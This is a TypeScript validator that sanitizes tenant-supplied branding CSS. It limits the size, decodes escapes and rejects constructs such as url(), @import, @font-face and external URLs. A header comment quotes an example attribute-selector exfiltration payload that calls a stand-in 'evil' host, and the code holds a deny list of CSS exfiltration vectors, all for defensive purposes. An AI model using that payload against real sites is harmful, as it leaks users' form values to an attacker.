/**
 * Tenant white-label CSS is injected verbatim into a <style> for every user of
 * the tenant (client AppShell). textContent keeps it inside the element and the
 * CSP keeps scripts out, but CSS itself can exfiltrate: with img-src https:
 * allowed, `input[value^="a"]{background:url(https://evil/a)}` reads attribute
 * values one character at a time, and @import / -moz-binding / expression()
 * are the classic escalation vectors. The column was an unbounded text with a
 * plain z.string() — a 1 MB stylesheet served on every page load. A tenant
 * admin is the author, so this is tenant-admin → tenant-user hardening, not a
 * privilege boundary.
 */
export const CUSTOM_CSS_MAX_BYTES = 65536;

const FORBIDDEN = [
  { re: /url\s*\(/i, why: "url() is not allowed (external resource loads / attribute exfiltration)" },
  // image-set() and src() take bare string URLs, and @font-face carries a src —
  // the same attribute-selector exfiltration url() enables, and img-src https:
  // in the CSP lets the fetch through.
  { re: /(?:-webkit-)?image-set\s*\(/i, why: "image-set() is not allowed (external resource loads / attribute exfiltration)" },
  { re: /\bsrc\s*\(/i, why: "src() is not allowed" },
  { re: /@font-face\b/i, why: "@font-face is not allowed" },
  { re: /@import\b/i, why: "@import is not allowed" },
  { re: /expression\s*\(/i, why: "expression() is not allowed" },
  { re: /-moz-binding\b/i, why: "-moz-binding is not allowed" },
  { re: /\bbehavior\s*:/i, why: "behavior: is not allowed" },
  { re: /<\/?\s*style\b/i, why: "style tags are not allowed" },
  { re: /javascript\s*:/i, why: "javascript: is not allowed" },
  // Catch-all, LAST: a bare external URL is refused even when it reaches the
  // stylesheet through a construct not named above. It is ordered last so the
  // specific rule is what the operator is told (an "@import" stays "@import",
  // not "external URLs"), which is what the refusal messages are pinned on.
  { re: /https?:\/\//i, why: "external URLs are not allowed in branding CSS" },
];

/** Comments and escaped characters can hide a token from a naive regex. */
function normalize(css: string): string {
  return css
    .replace(/\/\*[\s\S]*?\*\//g, "")           // strip comments
    .replace(/\\([0-9a-f]{1,6})\s?/gi, (_, h) => { // decode CSS hex escapes
      const cp = parseInt(h, 16); return cp > 0 && cp < 0x10ffff ? String.fromCodePoint(cp) : "";
    })
    .replace(/\\(.)/g, "$1");                         // and single-char escapes
}

/** Returns a problem string when the stylesheet must be refused, else null. */
export function customCssProblem(css: unknown): string | null {
  if (css == null || css === "") return null;
  if (typeof css !== "string") return "customCss must be a string";
  if (Buffer.byteLength(css, "utf8") > CUSTOM_CSS_MAX_BYTES) return `customCss exceeds ${CUSTOM_CSS_MAX_BYTES} bytes`;
  const n = normalize(css);
  for (const f of FORBIDDEN) if (f.re.test(n)) return `customCss: ${f.why}`;
  return null;
}
